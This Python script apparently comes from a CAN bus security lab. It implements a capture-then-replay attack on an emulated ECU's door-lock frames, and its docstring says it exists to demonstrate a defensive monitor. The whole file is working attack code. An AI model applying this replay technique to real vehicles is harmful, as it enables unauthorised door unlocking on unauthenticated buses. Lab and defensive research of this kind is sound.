"""attacks/replay_attack.py -- capture-then-replay against the emulated ECU.

Captures a window of door-lock traffic, then replays it later to reproduce the
recorded state -- the essence of a replay attack on an unauthenticated bus.
Demonstrated end-to-end so the defensive monitor can be shown catching it.
"""
import os, sys, time
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from canlab_common import open_bus, frame, ID_DOORS  # noqa: E402


def replay_doors(capture_seconds=1.0, replay_count=30):
    bus = open_bus()
    # 1) capture door frames
    recorded = []
    end = time.time() + capture_seconds
    while time.time() < end:
        m = bus.recv(timeout=0.3)
        if m and m.arbitration_id == ID_DOORS:
            recorded.append(bytes(m.data))
    # 2) replay a chosen recorded frame repeatedly
    if not recorded:
        bus.shutdown()
        return 0
    sample = recorded[0]
    for _ in range(replay_count):
        bus.send(frame(ID_DOORS, sample))
        time.sleep(0.01)
    bus.shutdown()
    print(f"[replay] captured {len(recorded)} door frames, replayed {replay_count}")
    return replay_count


if __name__ == "__main__":
    replay_doors()
